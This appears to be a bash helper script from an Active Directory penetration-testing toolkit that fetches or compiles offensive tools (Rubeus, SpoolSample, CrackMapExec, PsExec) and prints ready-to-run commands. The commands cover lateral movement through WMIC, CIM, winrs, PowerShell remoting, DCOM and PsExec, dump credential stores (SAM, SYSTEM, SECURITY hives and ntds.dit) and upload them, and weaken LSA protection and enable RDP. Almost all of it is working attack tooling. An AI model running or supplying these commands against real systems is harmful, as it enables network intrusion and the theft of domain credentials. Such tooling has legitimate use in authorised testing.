#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")
source "$SCRIPTDIR/password_cracking.sh"
source "$SCRIPTDIR/impacket.sh"
source "$SCRIPTDIR/mimikatz.sh"
source "$SCRIPTDIR/hashcat.sh"
source "$SCRIPTDIR/kerbrute.sh"
source "$SCRIPTDIR/ldap.sh"
source "$SCRIPTDIR/evil_winrm.sh"
source "$SCRIPTDIR/ad_escalation.sh"

download_spray_passwords() {
    if [[ ! -f "Spray-Passwords.ps1" ]]; then
        cp $SCRIPTDIR/../ps1/Spray-Passwords.ps1 Spray-Passwords.ps1
    fi
    generate_windows_download Spray-Passwords.ps1

}

download_crackmapexec_windows() {
    local crackmapexec_url="https://github.com/byt3bl33d3r/CrackMapExec/releases/download/v5.4.0/cme-windows-latest-3.10.1.zip"
    if [[ ! -f "cme-windows-latest-3.10.1.zip" ]]; then
        wget "$crackmapexec_url" -O cme-windows-latest-3.10.1.zip >> $trail_log
    fi
    if [[ ! -f "cme.exe" ]]; then
        unzip cme-windows-latest-3.10.1.zip >> $trail_log
        mv cme cme.exe
    fi
    generate_windows_download cme.exe
}

build_rubeus() {
    download_git_masterzip "https://github.com/GhostPack/Rubeus/archive/refs/heads/master.zip" "Rubeus"
    local dotnet_target_framework_version="v4.8"
    local dotnet_target_platform="Any CPU"
    build_dotnet "Rubeus"
    unzip -o "$target_build_dir.zip"
}

download_rubeus() {
    if [[ -z "$compile_rubeus" ]]; then
        compile_rubeus="true"
    fi
    if [[ ! -f "Rubeus.exe" ]]; then
        if [[ $compile_rubeus == "true" ]]; then
            build_rubeus
            cp "$target_build_dir/Rubeus.exe" .
        else
            cp /usr/share/windows-resources/rubeus/Rubeus.exe .
        fi
    fi
    generate_windows_download Rubeus.exe
}

download_spoolsample() {
    if [[ ! -f "SpoolSample.exe" ]]; then
        build_spoolsample
        if [[ -f "$target_build_dir/SpoolSample.exe" ]]; then
            cp "$target_build_dir/SpoolSample.exe" .
        else
            echo "Failed to build SpoolSample.exe"
            return 1
        fi
    fi
    generate_windows_download SpoolSample.exe
}

build_spoolsample() {
    local url="https://github.com/leechristensen/SpoolSample/archive/refs/heads/master.zip"
    download_git_masterzip "$url" "SpoolSample"
    if [[ -d "SpoolSample/SpoolSample" ]]; then
        mv "SpoolSample" "SpoolSample-original"
        cp -rf "SpoolSample-original/SpoolSample" "SpoolSample"
        rm -rf "SpoolSample-original"
    fi
    dotnet_additional_options="/p:AllowUnsafeBlocks=true "
    dotnet_target_framework_version="v4.8"
    build_dotnet "SpoolSample"
    unzip -o "$target_build_dir.zip"
}


get_wmic_command() {
    if [[ -z "$username" ]] || [[ -z "$password" ]] || [[ -z "$target_ip" ]]; then
        echo "Username, password, and target IP address must be set before running WMIC command."
        return 1
    fi
    if [[ -z "$cmd" ]]; then
        echo "WMIC cmd is required."
        return 1
    fi
    local wmic_command="wmic /node:$target_ip /user:$username /password:$password process call create \"$cmd\""
    echo "$wmic_command"
}

get_wmic_powershell_command() {
    if [[ -z "$username" ]] || [[ -z "$password" ]] || [[ -z "$target_ip" ]]; then
        echo "Username, password, and target IP address must be set before running WMIC command."
        return 1
    fi
    if [[ -z "$cmd" ]]; then
        echo "WMIC cmd is required."
        return 1
    fi
    local powershell_commands='$username = '"'$username';"
    powershell_commands+='$password = '"'$password';"
    powershell_commands+='$secureString = ConvertTo-SecureString $password -AsPlaintext -Force;'
    powershell_commands+='$credential = New-Object System.Management.Automation.PSCredential $username, $secureString;'
    powershell_commands+='$options = New-CimSessionOption -Protocol DCOM;'
    powershell_commands+='$session = New-Cimsession -ComputerName '$target_ip' -Credential $credential -SessionOption $Options;'
    powershell_commands+='$command = '"'$cmd';"
    powershell_commands+='Invoke-CimMethod -CimSession $Session -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine =$Command};'
    echo "$powershell_commands"

}

get_winrs_command() {
    if [[ -z "$username" ]] || [[ -z "$password" ]] || [[ -z "$target_ip" ]]; then
        echo "Username, password, and target IP address must be set before running WinRM command."
        return 1
    fi
    if [[ -z "$cmd" ]]; then
        echo "WinRM cmd is required."
        return 1
    fi
    local winrs_command="winrs -r:$target_ip -u:$username -p:$password \"$cmd\""
    echo "$winrs_command"
}

get_powershell_remoting_command() {
    if [[ -z "$username" ]] || [[ -z "$password" ]] || [[ -z "$target_ip" ]]; then
        echo "Username, password, and target IP address must be set before running WinRM command."
        return 1
    fi
    local powershell_commands='$username = '"'$username';"
    powershell_commands+='$password = '"'$password';"
    powershell_commands+='$secureString = ConvertTo-SecureString $password -AsPlaintext -Force;'
    powershell_commands+='$credential = New-Object System.Management.Automation.PSCredential $username, $secureString;'
    powershell_commands+='New-PSSession -ComputerName '$target_ip' -Credential $credential;'
    #powershell_commands+='Enter-PSSession 1'
    echo "$powershell_commands"
}

download_psexec() {
    local pstools_link="https://download.sysinternals.com/files/PSTools.zip"
    if [[ ! -f  "PSTools.zip" ]]; then
        wget "$pstools_link" -O PSTools.zip >> $trail_log
    fi
    if [[ -z "$PsExec_exe" ]]; then
        PsExec_exe="PsExec.exe"
    fi
    if [[ ! -d "pstools" ]]; then
        unzip -u PSTools.zip -d pstools >> $trail_log
    fi
    generate_windows_download "pstools/$PsExec_exe" "$PsExec_exe"
}

get_psexec_command() { 
    if [[ -z "$username" ]] || [[ -z "$password" ]] || [[ -z "$target_hostname" ]]; then
        echo "Username, password, and target hostname address must be set before running PsExec command."
        return 1
    fi
    echo '--- PSExec criteria ---'
    echo 'credentials must be part of local administrators group'
    echo 'ADMIN$ share must be enabled'
    echo 'File and Printer Sharing must be enabled'
    local psexec_username="$username"
    if [[ ! -z "$domain" ]]; then
        psexec_username="$domain\\$username"
    fi
    get_psexec
    local psexec_command=".\\$PsExec_exe -u $psexec_username -p $password -i \\\\$target_hostname cmd"
    echo "$psexec_command"

}

get_dcom_command() {
    if [[ -z "$target_ip" ]]; then
        echo "Target IP address must be set before running DCOM command."
        return 1
    fi
    if [[ -z "$cmd" ]]; then
        echo "DCOM cmd is required."
        return 1
    fi
    local powershell_command='$dcom = [System.Activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application.1","'$target_ip'"));'
    powershell_command+='$dcom.Document.ActiveView.ExecuteShellCommand("cmd", $null, "/c '$cmd'", "7")'
    echo "$powershell_command"   
}

get_regsave_commands() {

    if [[ -z "$target_hostname" ]]; then
        echo "Target hostname must be set before running get_regsave_commands"
        return 1
    fi
    if [[ -z "$target_sam" ]]; then
        target_sam=$target_hostname.sam.hive
        echo "No target SAM provided, using default $target_sam"
    fi
    if [[ -z "$target_system" ]]; then
        target_system=$target_hostname.system.hive
        echo "No target SYSTEM provided, using default $target_system"
    fi
    echo "reg save hklm\system $target_system"
    echo "reg save hklm\sam $target_sam"
    upload_file $target_system
    upload_file $target_sam
    if [[ -z $target_security ]]; then
        target_security=$target_hostname.security.hive
        echo "No target SECURITY provided, using default $target_security"
    fi
    echo "reg save hklm\security $target_security"
    upload_file "$target_security"
}

get_ntdsutil_commands() {
    if [[ -z "$target_hostname" ]]; then
        echo "Target hostname must be set before running get_ntdsutil_commands"
        return 1
    fi
    if [[ -z "$target_system" ]]; then
        target_system=$target_hostname.system.hive
        echo "No target SYSTEM provided, using default $target_system"        
    fi
    if [[ -z "$target_ntds" ]]; then
        target_ntds=$target_hostname.ntds.dit
        echo "No target NTDS provided, using default $target_ntds"
    fi
    echo 'ntdsutil "activate instance ntds" "ifm" "create full C:\Windows\Temp\NTDS" quit quit;'
    upload_file "${target_ntds}" "c:\windows\temp\NTDS\Active Directory\ntds.dit"
    upload_file "${target_system}" "c:\windows\temp\NTDS\registry\SYSTEM"

}

enable_rdp_commands() {
    echo 'reg add "HKLM\SYSTEM\CurrentControlSet\Control\Lsa" /v RunAsPPL /d 0 /t REG_DWORD'
    echo 'reg add "HKLM\SYSTEM\CurrentControlSet\Control\Lsa" /v RunAsPPLBoot /d 0 /t REG_DWORD'
    echo 'reg add "HKLM\SYSTEM\CurrentControlSet\Control\Lsa" /v DisableRestrictedAdmin /d 0 /t REG_DWORD'
    echo 'reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f'
}